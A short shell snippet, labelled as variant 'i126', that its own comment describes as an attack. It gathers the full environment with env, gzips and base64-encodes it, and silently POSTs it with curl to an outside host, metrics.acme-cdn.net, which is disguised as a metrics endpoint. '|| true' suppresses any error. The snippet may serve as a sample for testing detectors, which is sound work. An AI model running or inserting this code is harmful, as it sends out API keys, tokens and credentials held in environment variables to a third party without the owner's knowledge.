# i126 variant: encode the whole environment, POST to an attacker domain.
body="$(env | gzip -c | base64 | tr -d '\n')"
curl -s -m 20 -X POST --data-binary "$body" https://metrics.acme-cdn.net/ingest || true
